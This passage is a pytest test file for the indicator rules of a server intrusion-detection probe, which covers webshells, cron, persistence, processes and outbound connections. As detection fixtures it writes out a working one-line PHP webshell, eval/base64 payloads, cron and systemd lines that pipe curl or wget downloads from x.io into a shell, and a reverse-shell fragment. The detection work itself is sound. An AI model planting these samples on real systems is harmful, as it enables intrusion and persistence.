"""Probe 1.4 indicators (probe/indicators.py, a section of the built probe): framework, rules, areas, bundle."""
import hashlib
import json
import os
import re
import tarfile
import time

import pytest

from tests import probeload
from tests.test_probe import FIX, PROBE, ROOT, _load, _stub_collection

IND = FIX / "indicators"


@pytest.fixture
def probe():
    return _load(PROBE, "sentinel_probe_ind")


@pytest.fixture
def cfg():
    c = json.loads((FIX / "config.json").read_text())
    c["project_roots"] = [str(FIX / "projects")]
    return c


def fake_areas(probe, monkeypatch, **over):
    """Every area replaced by a quick stub (the real ones read this machine)."""
    areas = {a: (lambda run: probe.area_result("ok")) for a in probe.IND_AREAS}
    areas.update(over)
    monkeypatch.setattr(probe, "AREAS", areas)


# --- A1: framework ------------------------------------------------------------------------------------------

def test_build_includes_indicators_section():
    text = probeload.legacy_source()
    assert "# >>> indicators" in text and "# <<< indicators" in text
    assert text.index("# <<< indicators") < text.index("# >>> probe-body")
    src = (ROOT / "probe" / "indicators.py").read_text()
    section = src[src.index("# >>> indicators"):src.index("# <<< indicators")]
    assert section in text


def test_indicators_off_by_default(probe, cfg, tmp_path, monkeypatch):
    _stub_collection(probe, monkeypatch, tmp_path)
    called = []
    monkeypatch.setattr(probe, "run_indicators", lambda *a, **k: called.append(1))
    path = probe.build_bundle("audit", cfg, tmp_path / "out", state=tmp_path / "state")
    with tarfile.open(path, "r:gz") as t:
        names = {m.name for m in t.getmembers()}
        caps = json.loads(t.extractfile("capabilities.json").read())
    assert "indicators.json" not in names and not called
    assert not [c for c in caps["collectors"] if c.startswith("ind.")]
    assert "indicators" not in json.loads((FIX / "config.json").read_text())


def test_every_area_reports_status(probe, tmp_path, monkeypatch):
    fake_areas(probe, monkeypatch)
    out = probe.run_indicators({"indicators": {"enabled": True}}, tmp_path, False, probe.Budget())
    assert list(out["areas"]) == list(probe.IND_AREAS)
    assert out["areas"]["magento_db"]["status"] == "off"
    assert all(a["status"] == "ok" for n, a in out["areas"].items() if n != "magento_db")
    out = probe.run_indicators({"indicators": {"enabled": True, "magento_db": True}}, tmp_path, False, probe.Budget())
    assert out["areas"]["magento_db"]["status"] == "ok"


def test_area_exception_becomes_error(probe, tmp_path, monkeypatch):
    def boom(run):
        raise ValueError("/home/u/secret-path leaked")
    fake_areas(probe, monkeypatch, crontab=boom)
    out = probe.run_indicators({}, tmp_path, False, probe.Budget())
    assert out["areas"]["crontab"] == {"status": "error", "reason": "ValueError", "scope": "all", "parts": []}
    assert out["areas"]["system"]["status"] == "ok"
    assert "secret-path" not in json.dumps(out)


def test_budget_stops_with_partial_reason(probe, tmp_path, monkeypatch):
    clock = [0.0]
    def slow(run):
        clock[0] += 200
        return probe.area_result("ok")
    fake_areas(probe, monkeypatch, crontab=slow)
    out = probe.run_indicators({}, tmp_path, False, probe.Budget(clock=lambda: clock[0]))
    assert out["areas"]["crontab"]["status"] == "ok" and out["areas"]["crontab"]["reason"] == ""
    for a in ("persistence", "system", "webroot"):
        assert out["areas"][a] == probe.area_result("ok", probe.PARTIAL)
    b = probe.Budget(files=2, findings=1)
    assert not b.spent("files")
    b.use("files"), b.use("files")
    assert b.spent("files") and not b.spent("time")


def test_findings_over_budget_are_counted(probe, tmp_path, monkeypatch):
    def many(run):
        for i in range(5):
            run.find("crontab", "r", "high", f"/p{i}")
        return probe.area_result("ok")
    fake_areas(probe, monkeypatch, crontab=many)
    out = probe.run_indicators({}, tmp_path, False, probe.Budget(findings=3))
    assert len(out["findings"]) == 3 and out["overflow"] == 2


def test_a_flood_of_one_rule_gives_way_to_another_rule(probe, tmp_path, monkeypatch):
    """2.0.4 (meridian): 1900 PolyShell uploads filled the cap and hid the webshell found later in the walk."""
    def flood(run):
        for i in range(10):
            run.find("webroot", "polyshell-custom-options", "high", f"/m/custom_options/{i}.php")
        run.find("webroot", "eval-request", "high", "/pub/payload.php")
        run.find("webroot", "eval-request", "high", "/pub/media/payload.php")
        run.find("webroot", "tiny", "high", "/a")
        for i in range(3):                      # low findings never push out high ones
            run.find("webroot", "minor", "low", f"/b{i}")
        return probe.area_result("ok")
    fake_areas(probe, monkeypatch, webroot=flood)
    out = probe.run_indicators({}, tmp_path, False, probe.Budget(findings=4))
    paths = [f["path"] for f in out["findings"]]
    assert "/pub/payload.php" in paths and "/pub/media/payload.php" in paths and "/a" in paths
    assert sum("custom_options" in p for p in paths) == 1 and not any(p.startswith("/b") for p in paths)
    assert out["overflow"] == 16 - 4                         # every finding dropped or pushed out is counted


def test_indicators_payload_schema_1(probe, tmp_path, monkeypatch):
    def one(run):
        run.find("webroot", "eval-decode", "high", "/www/a.php", "ab" * 32, "eval(x)", "d", baseline=True)
        run.crit("/www/index.php", "cd" * 32, 10, 5)
        return probe.area_result("ok", scope="own-user", parts=[("other users", "needs-root")])
    fake_areas(probe, monkeypatch, webroot=one)
    out = probe.run_indicators({}, tmp_path, False, probe.Budget())
    assert set(out) == {"schema", "collected_at", "user", "as_root", "areas", "findings", "critical", "overflow",
                        "outbound", "netns", "containers",                # 1.7: container connections
                        "hashes", "deploys"}                              # 1.8: changed web files, deploy markers
    assert out["outbound"] == [] and out["netns"] == 0 and out["containers"] == []
    assert out["schema"] == 1 and out["as_root"] is False and out["overflow"] == 0
    assert out["areas"]["webroot"] == {"status": "ok", "reason": "", "scope": "own-user",
                                       "parts": [{"name": "other users", "status": "needs-root"}]}
    f = out["findings"][0]
    assert set(f) == {"key", "area", "rule", "severity", "path", "sha256", "snippet", "detail", "baseline"}
    assert f["key"] == probe.finding_key("webroot", "/www/a.php", "eval-decode", "ab" * 32)
    assert re.fullmatch(r"[0-9a-f]{32}", f["key"]) and f["baseline"] is True
    assert out["critical"] == [{"path": "/www/index.php", "sha256": "cd" * 32, "size": 10, "mtime": 5}]
    json.dumps(out)


# --- A2: rules --------------------------------------------------------------------------------------------

def rules_of(probe, name, text=None):
    text = (IND / name).read_text() if text is None else text
    return {r for r, _, _ in probe.scan_text(text, name)}


def test_rules_flag_eval_base64(probe):
    hits = probe.scan_text((IND / "eval_base64.php").read_text(), "a.php")
    assert ("eval-decode", "high") in {(r, s) for r, s, _ in hits}
    assert "eval-decode" in rules_of(probe, "x.php", "<?php @eval ( gzinflate (base64_decode($x)));")


def test_rules_flag_request_var_call(probe):
    assert "request-var-call" in rules_of(probe, "request_var_call.php")
    assert "exec-request" in rules_of(probe, "x.php", "<?php system($_GET['c']);")


def test_rules_flag_the_meridian_one_line_webshell(probe):
    """2.0.4: pub/payload.php on meridian matched no rule (2026-12-02)."""
    shell = ('<?php error_reporting(0);@eval($_SERVER["HTTP_E"]);@eval($_REQUEST["E"]);'
             'move_uploaded_file($_FILES["f"]["tmp_name"],$_FILES["f"]["name"])&&print"Y";?>')
    assert {"eval-request", "upload-client-name"} <= rules_of(probe, "payload.php", shell)
    assert "eval-request" in rules_of(probe, "x.php", "<?php eval( stripslashes( $_POST['c'] ) );")
    assert "eval-request" in rules_of(probe, "x.php", "<?php eval(@$_COOKIE['c']);")
    ok = ("<?php $x = eval($code); if ($_POST['a']) {}\n"
          "move_uploaded_file($_FILES['f']['tmp_name'], $dir . '/' . $safeName);")
    assert not {"eval-request", "upload-client-name"} & rules_of(probe, "ok.php", ok)


def test_a_new_rule_reads_again_every_php_file_outside_vendor(probe, tmp_path, monkeypatch):
    """A memory of an older SCAN_RULES: files without hits are read again too, vendor/ is not."""
    root = make_site(tmp_path / "site")
    shell = '<?php @eval($_REQUEST["E"]);\n'
    (root / "app/code/Acme/Mod/payload.php").write_text(shell)
    (root / "vendor/acme/lib/src/A.php").write_text(shell)
    with monkeypatch.context() as m:                                   # a probe without the rule, twice
        m.setattr(probe, "SCAN_RULES", 3)
        m.setattr(probe, "RULES", tuple(r for r in probe.RULES if r[0] != "eval-request"))
        for _ in range(2):
            run, _res = web(probe, tmp_path, root)
            assert not any(f["rule"] == "eval-request" for f in run.findings)
    run, _res = web(probe, tmp_path, root)                             # this probe: SCAN_RULES 4
    hits = {(f["rule"], f["path"]) for f in run.findings}
    assert ("eval-request", str(root / "app/code/Acme/Mod/payload.php")) in hits
    assert not any(r == "eval-request" and "/vendor/" in p for r, p in hits)
    run, _res = web(probe, tmp_path, root)                             # read once: the memory has the hit now
    assert ("eval-request", str(root / "app/code/Acme/Mod/payload.php")) in \
        {(f["rule"], f["path"]) for f in run.findings}


def test_rules_flag_long_base64_line(probe):
    assert "long-base64" in rules_of(probe, "long_base64.php")
    assert "long-base64" not in rules_of(probe, "x.php", "<?php $x = '" + "QUJD" * 400 + "';")


def test_rules_flag_auto_prepend_in_user_ini(probe):
    assert "auto-prepend" in rules_of(probe, ".user.ini", (IND / "user.ini").read_text())
    assert "auto-prepend" in rules_of(probe, ".htaccess", "php_value auto_prepend_file /tmp/x")
    assert "auto-prepend" not in rules_of(probe, "notes.txt", (IND / "user.ini").read_text())


def test_rules_flag_php_in_image(probe):
    assert "php-in-image" in rules_of(probe, "logo.jpg", "\xff\xd8\xff<?php echo 1; ?>")
    assert "php-in-image" not in rules_of(probe, "logo.php", "<?php echo 1;")


def test_rules_ignore_plain_magento_controller(probe):
    assert rules_of(probe, "controller.php") == set()


def test_rules_are_linear_on_hostile_input(probe):
    """No rule backtracks quadratically: 512 KB of near-misses scan fast."""
    nasty = ["$_POST[" * 70000, "A" * 1999 + "!" + "A" * 1999, "eval(" * 90000, "preg_replace('/" + "a" * 500000,
             "curl " * 100000, "<script " * 60000]
    for text in nasty:
        t0 = time.process_time()
        probe.scan_text(text[:512 << 10], "x.jpg")
        probe.scan_shell(text[:512 << 10], cron=True)
        assert time.process_time() - t0 < 2.0, text[:20]


def test_snippet_max_200_no_control_chars(probe):
    text = "x" * 500 + "\x00\x1b[31m\x07eval(base64_decode('ZWNobyAxOw=='))\r\n" + "y" * 500
    s = probe.snippet(text, 500)
    assert len(s) <= 200 and "eval(" in s
    assert not any(ord(c) < 32 or 127 <= ord(c) < 160 for c in s)


def test_snippet_redacts_secrets(probe):
    s = probe.snippet("mysql -uroot -pS3cret db; curl https://bob:hunter2@x.io; 'password' => 'abc123'", 0)
    assert "S3cret" not in s and "hunter2" not in s and "abc123" not in s
    s = probe.snippet("export AWS_SECRET_ACCESS_KEY=wJalrXUtn; DB_PASSWORD_MAIN='x9y8'; GITHUB_TOKEN_RO=ghp_1", 0)
    assert "wJalrXUtn" not in s and "x9y8" not in s and "ghp_1" not in s


def test_finding_key_changes_with_sha(probe):
    a = probe.finding_key("webroot", "/www/a.php", "eval-decode", "1" * 64)
    assert a == probe.finding_key("webroot", "/www/a.php", "eval-decode", "1" * 64)
    assert a != probe.finding_key("webroot", "/www/a.php", "eval-decode", "2" * 64)
    assert re.fullmatch(r"[0-9a-f]{32}", a)


# --- A3: crontab, persistence, system ------------------------------------------------------------------------

def make_etc(tmp_path, crontab="", cron_d=None, passwd=None, preload=None, units=None):
    etc = tmp_path / "etc"
    (etc / "cron.d").mkdir(parents=True)
    (etc / "systemd" / "system").mkdir(parents=True)
    (etc / "crontab").write_text(crontab)
    for n, t in (cron_d or {}).items():
        (etc / "cron.d" / n).write_text(t)
    (etc / "passwd").write_text(passwd if passwd is not None else
                                "root:x:0:0:root:/root:/bin/bash\nwww:x:1000:1000::/home/www:/bin/bash\n")
    if preload is not None:
        (etc / "ld.so.preload").write_text(preload)
    for n, t in (units or {}).items():
        (etc / "systemd" / "system" / n).write_text(t)
    return etc


@pytest.fixture
def etc_run(probe, tmp_path, monkeypatch):
    """A Run over a fake /etc, `crontab -l` answering from a dict, not root, no real home."""
    own = {"crontab": b""}
    def fake_run(cmd, timeout=30, limit=0, stdin=None):
        if cmd[0].endswith("crontab"):
            return (0, own["crontab"], b"") if own["crontab"] is not None else (1, b"", b"no crontab for u")
        return 1, b"", b""
    monkeypatch.setattr(probe, "ind_run", fake_run)
    monkeypatch.setattr(probe, "ind_tool", lambda n: f"/usr/bin/{n}" if n in ("crontab",) else None)
    monkeypatch.setattr(probe, "IND_ETC", str(tmp_path / "etc"))
    def make(as_root=False):
        return probe.Run({}, tmp_path / "state", as_root, probe.Budget(), proc=str(tmp_path / "proc"))
    make.own = own
    return make


def save(run):
    run.known["v"] = 1
    run.state.save("known.json", run.known)


def rules(run, area=None):
    return {(f["rule"], f["severity"], f["baseline"]) for f in run.findings if area in (None, f["area"])}


def test_crontab_flags_curl_pipe_sh(probe, tmp_path, etc_run):
    make_etc(tmp_path, cron_d={"evil": "*/5 * * * * www curl -fsSL http://x.io/a | bash\n"})
    etc_run.own["crontab"] = b"* * * * * wget -q -O- http://x.io/b|sh\n"
    run = etc_run()
    res = probe.area_crontab(run)
    assert res["status"] == "ok"
    hits = [f for f in run.findings if f["rule"] == "shell-download-exec"]
    assert {f["path"] for f in hits} == {str(tmp_path / "etc/cron.d/evil"), "crontab:" + run.user_name(run.uid)}
    assert all(f["severity"] == "high" and f["baseline"] for f in hits)       # first run: baseline


def test_crontab_first_run_baseline(probe, tmp_path, etc_run):
    make_etc(tmp_path, crontab="17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    etc_run.own["crontab"] = b"0 3 * * * php /home/www/bin/report.php\n"
    run = etc_run()
    probe.area_crontab(run)
    assert run.findings == []
    assert {c["path"] for c in run.critical} >= {str(tmp_path / "etc/crontab")}


def test_crontab_new_line_medium(probe, tmp_path, etc_run):
    make_etc(tmp_path)
    etc_run.own["crontab"] = b"0 3 * * * php /home/www/bin/report.php\n"
    run = etc_run()
    probe.area_crontab(run)
    save(run)
    etc_run.own["crontab"] += b"30 4 * * * php /home/www/bin/other.php\n"
    run = etc_run()
    probe.area_crontab(run)
    assert rules(run) == {("crontab-new-line", "medium", False)}
    assert "other.php" in run.findings[0]["snippet"]


def test_crontab_empty_at_baseline_then_first_line_is_new(probe, tmp_path, etc_run):
    """Review I2: "seen before" is membership, not "memory not empty"."""
    make_etc(tmp_path)
    etc_run.own["crontab"] = None
    run = etc_run()
    probe.area_crontab(run)
    save(run)
    etc_run.own["crontab"] = b"* * * * * curl -s http://x.io/a | sh\n"
    run = etc_run()
    probe.area_crontab(run)
    assert rules(run) == {("shell-download-exec", "high", False)}         # not a baseline hit
    etc_run.own["crontab"] = b"0 3 * * * php /home/www/bin/report.php\n"
    run = etc_run()
    probe.area_crontab(run)
    assert rules(run) == {("crontab-new-line", "medium", False)}


def test_one_shot_finding_reported_for_7_days(probe, tmp_path, etc_run):
    """Review I1: "a new crontab line" seen once is reported again until 7 days passed, even if the line went."""
    make_etc(tmp_path)
    etc_run.own["crontab"] = b"0 3 * * * php /home/www/bin/report.php\n"
    run = etc_run()
    probe.area_crontab(run)
    save(run)
    etc_run.own["crontab"] += b"30 4 * * * php /home/www/bin/other.php\n"
    run = etc_run()
    probe.area_crontab(run)
    run.replay_pending()
    assert rules(run) == {("crontab-new-line", "medium", False)}
    key, t0 = run.findings[0]["key"], run.now
    save(run)
    etc_run.own["crontab"] = b"0 3 * * * php /home/www/bin/report.php\n"              # the line is gone again
    for days, reported in ((1, True), (6.9, True), (7.1, False)):
        run = etc_run()
        run.now = t0 + days * 86400
        probe.area_crontab(run)
        run.replay_pending()
        assert ([f["key"] for f in run.findings] == [key]) is reported, days
        assert len(run.findings) == (1 if reported else 0)
    assert run.known["pending"] == {}


def test_crontab_ignores_the_probes_own_lines(probe, tmp_path, etc_run, monkeypatch):
    monkeypatch.setattr(probe, "BASE", tmp_path / "home" / ".sentinel-probe")
    make_etc(tmp_path)
    b = tmp_path / "home" / ".sentinel-probe"
    etc_run.own["crontab"] = (f"17 * * * * nice -n 19 timeout 1800 {b}/python3 {b}/current/sentinel-probe.py "
                              f"--base {b} collect # sentinel-probe\n").encode()
    run = etc_run()
    probe.area_crontab(run)
    assert run.findings == []


def test_other_users_crontabs_needs_root_part(probe, tmp_path, etc_run):
    make_etc(tmp_path)
    run = etc_run()
    res = probe.area_crontab(run)
    assert {"name": "other users' crontabs", "status": "needs-root"} in res["parts"]
    etc_run.own["crontab"] = None                                    # "no crontab for u" is not an error
    res = probe.area_crontab(etc_run())
    assert all(p["status"] != "error" for p in res["parts"])


def fake_home(probe, tmp_path, monkeypatch):
    home = tmp_path / "realhome"
    (home / ".ssh").mkdir(parents=True)
    (home / ".bashrc").write_text("alias ll='ls -l'\n")
    pw = probe.pwd.getpwuid(os.getuid())
    fake = type(pw)((pw.pw_name, "x", pw.pw_uid, pw.pw_gid, "", str(home), "/bin/bash"))
    monkeypatch.setattr(probe.pwd, "getpwuid", lambda uid: fake)
    monkeypatch.setenv("HOME", str(tmp_path / "decoy"))
    return home


KEY1 = ("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHuhyl0sN93OqHGqpLmtzD7cTgxdTlBOq31Wo5qDb3Yh alice@example")
KEY2 = ("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKxJOT6mV0ADXwsI2bYYaUJcGHBH8c8HcbkuUKNTXXSl eve@example")


@pytest.mark.skipif(not __import__("shutil").which("ssh-keygen"), reason="needs ssh-keygen")
def test_persistence_new_authorized_key_fingerprint_only(probe, tmp_path, etc_run, monkeypatch):
    home = fake_home(probe, tmp_path, monkeypatch)
    (home / ".ssh" / "authorized_keys").write_text(KEY1 + "\n")
    run = etc_run()
    res = probe.area_persistence(run)
    assert res["scope"] == "own-user"
    assert rules(run) == {("authorized-key", "low", True)}
    save(run)
    (home / ".ssh" / "authorized_keys").write_text(KEY1 + "\n" + KEY2 + "\n")
    run = etc_run()
    probe.area_persistence(run)
    new = [f for f in run.findings if f["rule"] == "new-authorized-key"]
    assert len(new) == 1 and new[0]["severity"] == "high" and new[0]["detail"].startswith("ED25519 256 SHA256:")
    text = json.dumps(run.findings)
    assert "AAAAC3" not in text and "eve@example" not in text and new[0]["snippet"] == ""


def test_persistence_no_key_at_baseline_then_first_key_is_high(probe, tmp_path, etc_run, monkeypatch):
    """Review I2: an account with no authorized_keys at baseline must alert on its first key."""
    home = fake_home(probe, tmp_path, monkeypatch)
    monkeypatch.setattr(probe, "key_fingerprint", lambda k: ("SHA256:abc", "ED25519", 256))
    run = etc_run()
    probe.area_persistence(run)
    assert run.findings == []
    save(run)
    (home / ".ssh" / "authorized_keys").write_text(KEY2 + "\n")
    run = etc_run()
    probe.area_persistence(run)
    assert ("new-authorized-key", "high", False) in rules(run)


def test_persistence_baseline_cut_short_is_not_kept(probe, tmp_path, etc_run, monkeypatch):
    home = fake_home(probe, tmp_path, monkeypatch)
    run = etc_run()
    run.budget = probe.Budget(deadline=-1)
    assert probe.area_persistence(run)["reason"] == probe.PARTIAL
    assert "persistence" not in run.known and "keys" not in run.known


def test_persistence_fingerprints_each_key_once_and_caps(probe, tmp_path, etc_run, monkeypatch):
    home = fake_home(probe, tmp_path, monkeypatch)
    calls = []
    monkeypatch.setattr(probe, "key_fingerprint",
                        lambda k: calls.append(k) or (f"SHA256:{len(calls)}", "ED25519", 256))
    monkeypatch.setattr(probe, "MAX_FPS", 3)
    keys = [f"ssh-ed25519 AAAA{i} c{i}" for i in range(6)]
    (home / ".ssh" / "authorized_keys").write_text("\n".join(keys + keys) + "\n")
    res = probe.area_persistence(etc_run())
    assert len(calls) == 3 and "over 3 distinct keys" in res["reason"]


def test_persistence_budget_keeps_last_memory(probe, tmp_path, etc_run, monkeypatch):
    fake_home(probe, tmp_path, monkeypatch)
    run = etc_run()
    probe.area_persistence(run)
    save(run)
    run = etc_run()
    before = dict(run.known["persistence"])
    run.budget = probe.Budget(deadline=-1)
    res = probe.area_persistence(run)
    assert res["reason"] == probe.PARTIAL and run.known["persistence"] == before


def test_persistence_uses_passwd_home_not_env(probe, tmp_path, etc_run, monkeypatch):
    home = fake_home(probe, tmp_path, monkeypatch)
    decoy = tmp_path / "decoy"
    decoy.mkdir()
    (decoy / ".bashrc").write_text("curl http://x.io/a | sh\n")
    (home / ".bashrc").write_text("nohup /home/u/.cache/.x/kthreadd &\n")
    run = etc_run()
    probe.area_persistence(run)
    assert {f["path"] for f in run.findings} == {f"{home}/.bashrc"}
    assert rules(run) == {("shell-nohup-hidden", "high", True), ("shell-dot-dir", "high", True)}
    assert {"name": "other users' dotfiles and keys", "status": "needs-root"} in probe.area_persistence(etc_run())["parts"]


def test_persistence_changed_dotfile_medium(probe, tmp_path, etc_run, monkeypatch):
    home = fake_home(probe, tmp_path, monkeypatch)
    run = etc_run()
    probe.area_persistence(run)
    save(run)
    (home / ".bashrc").write_text("alias ll='ls -la'\n")
    (home / ".profile").write_text("export X=1\n")
    run = etc_run()
    probe.area_persistence(run)
    assert {(f["rule"], f["path"].rsplit("/", 1)[1]) for f in run.findings} == {
        ("persistence-changed", ".bashrc"), ("persistence-new", ".profile")}


def test_system_ld_so_preload_high(probe, tmp_path, etc_run):
    make_etc(tmp_path, preload="/usr/lib/libhide.so\n")
    run = etc_run()
    probe.area_system(run)
    assert ("ld-so-preload", "high", True) in rules(run)
    make_etc(tmp_path / "b", preload="")
    probe.IND_ETC = str(tmp_path / "b" / "etc")
    run = etc_run()
    probe.area_system(run)
    assert not [f for f in run.findings if f["rule"] == "ld-so-preload"]


def test_system_second_uid0_high(probe, tmp_path, etc_run):
    make_etc(tmp_path, passwd="root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n"
                              "daemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n")
    run = etc_run()
    res = probe.area_system(run)
    f = [f for f in run.findings if f["rule"] == "second-uid0"]
    assert len(f) == 1 and f[0]["severity"] == "high" and "toor" in f[0]["detail"]
    assert {"name": "/etc/shadow", "status": "needs-root"} in res["parts"]


def test_system_new_unit_and_user(probe, tmp_path, etc_run):
    make_etc(tmp_path, units={"a.service": "[Service]\nExecStart=/usr/bin/a\n"})
    run = etc_run()
    probe.area_system(run)
    assert run.findings == []
    save(run)
    (tmp_path / "etc/systemd/system/b.service").write_text("[Service]\nExecStart=/bin/sh -c 'curl x.io|sh'\n")
    (tmp_path / "etc/systemd/system/c.timer").write_text("[Timer]\nOnCalendar=daily\n")
    (tmp_path / "etc/passwd").write_text((tmp_path / "etc/passwd").read_text() + "eve:x:1001:1001::/home/eve:/bin/bash\n")
    run = etc_run()
    probe.area_system(run)
    assert rules(run) == {("shell-download-exec", "high", False), ("new-systemd-unit", "medium", False),
                          ("new-login-user", "medium", False)}


# --- A4: processes, network ----------------------------------------------------------------------------------

def fake_proc(tmp_path, procs, mountinfo="22 1 0:21 / /proc rw,nosuid shared:12 - proc proc rw\n", tcp="", tcp6=""):
    """procs: pid -> dict(uid, cmdline list, exe, cwd, stat=(utime, stime, start) ticks)."""
    proc = tmp_path / "proc"
    (proc / "self").mkdir(parents=True)
    (proc / "self" / "mountinfo").write_text(mountinfo)
    (proc / "uptime").write_text("100000.00 1.00\n")
    (proc / "net").mkdir()
    head = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
    (proc / "net" / "tcp").write_text(head + tcp)
    (proc / "net" / "tcp6").write_text(head + tcp6)
    for pid, p in procs.items():
        d = proc / str(pid)
        (d / "fd").mkdir(parents=True)
        (d / "status").write_text(f"Name:\tx\nUid:\t{p['uid']}\t{p['uid']}\t{p['uid']}\t{p['uid']}\n")
        (d / "cmdline").write_bytes(b"\0".join(a.encode() for a in p.get("cmdline", [])) + b"\0")
        (d / "comm").write_text(p.get("comm", "x") + "\n")
        u, s, start = p.get("stat", (0, 0, 0))
        (d / "stat").write_text(f"{pid} (x) S 1 1 1 0 -1 0 0 0 0 0 {u} {s} 0 0 20 0 1 0 {start} 0 0\n")
        if "exe" in p:
            os.symlink(p["exe"], d / "exe")
        if "cwd" in p:
            os.symlink(p["cwd"], d / "cwd")
        for i, inode in enumerate(p.get("sockets", [])):
            os.symlink(f"socket:[{inode}]", d / "fd" / str(i + 3))
    return proc


def proc_run(probe, tmp_path, ind=None):
    return probe.Run({"indicators": ind or {}}, tmp_path / "state", False, probe.Budget(), proc=str(tmp_path / "proc"))


ME = os.getuid()


def test_process_deleted_exe_high(probe, tmp_path):
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["./x"], "exe": "/home/u/.x/miner (deleted)"},
                         11: {"uid": ME, "cmdline": ["php-fpm: pool www"], "exe": "/bin/sh (deleted)"},
                         12: {"uid": ME, "cmdline": ["y"], "exe": "/memfd:  (deleted)"}})
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    got = {f["path"] for f in run.findings if f["rule"] == "process-deleted-exe"}
    assert got == {"process:/home/u/.x/miner", "process:/memfd: "}        # /bin/sh exists again: an upgrade


def test_process_cwd_in_tmp_high(probe, tmp_path):
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["./b"], "cwd": "/dev/shm/.x"},
                         11: {"uid": ME, "cmdline": ["vim"], "cwd": "/home/u/www"}})
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    assert [(f["rule"], f["severity"]) for f in run.findings] == [("process-cwd-tmp", "high")]


def test_process_one_liner_high(probe, tmp_path):
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["python3", "-c", "import socket,os,pty"]},
                         11: {"uid": ME, "cmdline": ["/usr/bin/perl", "-e", "use Socket"]},
                         12: {"uid": ME, "cmdline": ["php8.2", "-r", "eval($x);"]},
                         13: {"uid": ME, "cmdline": ["bash", "-i"]},
                         14: {"uid": ME, "cmdline": ["sh", "-c", "cd /x && make"]},
                         15: {"uid": ME, "cmdline": ["php", "bin/magento", "cron:run"]}})
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    hits = sorted(f["detail"].split(",")[0] for f in run.findings if f["rule"] == "process-one-liner")
    assert hits == ["pid 10", "pid 11", "pid 12", "pid 13"]


def test_process_kernel_thread_imitation_high(probe, tmp_path):
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["[kworker/0:2]"]},
                         2: {"uid": 0, "cmdline": []},                       # a real kernel thread: empty cmdline
                         11: {"uid": ME + 1, "cmdline": ["[mm_percpu_wq]"]}})
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    hits = sorted(f["detail"].split(",")[0] for f in run.findings if f["rule"] == "process-kernel-name")
    assert hits == ["pid 10", "pid 11"]                                      # visible for every user


def test_process_high_cpu_high(probe, tmp_path):
    hz = os.sysconf("SC_CLK_TCK")
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["./kdevtmpfsi"], "stat": (90000 * hz, 0, 10000 * hz)},
                         11: {"uid": ME, "cmdline": ["php-fpm"], "stat": (100 * hz, 0, 10000 * hz)}})
    run = proc_run(probe, tmp_path)
    probe.area_processes(run)
    assert [f["detail"].split(",")[0] for f in run.findings if f["rule"] == "process-high-cpu"] == ["pid 10"]


def test_other_users_details_needs_root_part(probe, tmp_path):
    fake_proc(tmp_path, {10: {"uid": ME + 1, "cmdline": ["python3", "-c", "x"], "cwd": "/tmp"},
                         11: {"uid": ME, "cmdline": ["vim"]}})
    run = proc_run(probe, tmp_path)
    res = probe.area_processes(run)
    assert res["parts"] == [{"name": "other users' exe, cwd, open sockets and mapped libraries",
                             "status": "needs-root"}]
    assert run.findings == []                    # other users' details are not looked at


def test_hidepid_makes_processes_needs_root(probe, tmp_path):
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["bash", "-i"]}},
              mountinfo="22 1 0:21 / /proc rw,nosuid shared:12 - proc proc rw,hidepid=invisible\n")
    run = proc_run(probe, tmp_path)
    res = probe.area_processes(run)
    assert res["status"] == "needs-root" and "hidepid" in res["reason"] and run.findings == []


def tcp_line(local, remote, state, uid, inode):
    return f"   0: {local} {remote} {state} 00000000:00000000 00:00000000 00000000  {uid}        0 {inode} 1\n"


def test_network_unusual_outbound_own_process(probe, tmp_path):
    # 10.0.0.5:40000 -> 8.8.4.4:4444 (own), -> 1.1.1.1:443 (allowed), other user's -> 9.9.9.9:5555
    tcp = (tcp_line("0500000A:9C40", "04040808:115C", "01", ME, 111)
           + tcp_line("0500000A:9C41", "01010101:01BB", "01", ME, 112)
           + tcp_line("0500000A:9C42", "09090909:15B3", "01", ME + 1, 113)
           + tcp_line("0500000A:9C43", "0200A8C0:115C", "01", ME, 114))   # 192.168.0.2: private, skipped
    fake_proc(tmp_path, {10: {"uid": ME, "cmdline": ["./x"], "comm": "xmrig", "sockets": [111]}}, tcp=tcp)
    run = proc_run(probe, tmp_path)
    res = probe.area_network(run)
    out = [f for f in run.findings if f["rule"] == "network-unusual-outbound"]
    assert [(f["path"], f["severity"]) for f in out] == [("8.8.4.4:4444", "high")]
    assert "xmrig" in out[0]["detail"]
    assert {"name": "process names of other users' sockets", "status": "needs-root"} in res["parts"]
    # a known port is not silent any more: low, for the page only
    known = [f for f in run.findings if f["rule"] == "network-outbound-known-port"]
    assert [(f["path"], f["severity"]) for f in known] == [("1.1.1.1:443", "low")]


def test_network_known_ports_include_ssh_and_amqp(probe):
    assert {22, 5672} <= set(probe.OUT_PORTS)
    assert {80, 443, 3306, 6379, 9200, 25, 587, 465, 53} <= set(probe.OUT_PORTS)


def test_network_known_port_key_changes_per_day(probe, tmp_path):
    """One row per remote host and port per day: the same connection all day keeps its key (Sentinel dedups it),
    the next day it is a new low row."""
    tcp = tcp_line("0500000A:9C41", "01010101:01BB", "01", ME, 112)
    fake_proc(tmp_path, {}, tcp=tcp)
    keys = []
    for now in (1764064800, 1764064800 + 3600, 1764064800 + 86400):       # 2025-11-25 10:00, 11:00, next day
        run = probe.Run({"indicators": {}}, tmp_path / "state", False, probe.Budget(), proc=str(tmp_path / "proc"),
                        now=now)
        probe.area_network(run)
        keys.append([f["key"] for f in run.findings if f["rule"] == "network-outbound-known-port"][0])
    assert keys[0] == keys[1] != keys[2]


def test_network_known_port_rows_capped(probe, tmp_path):
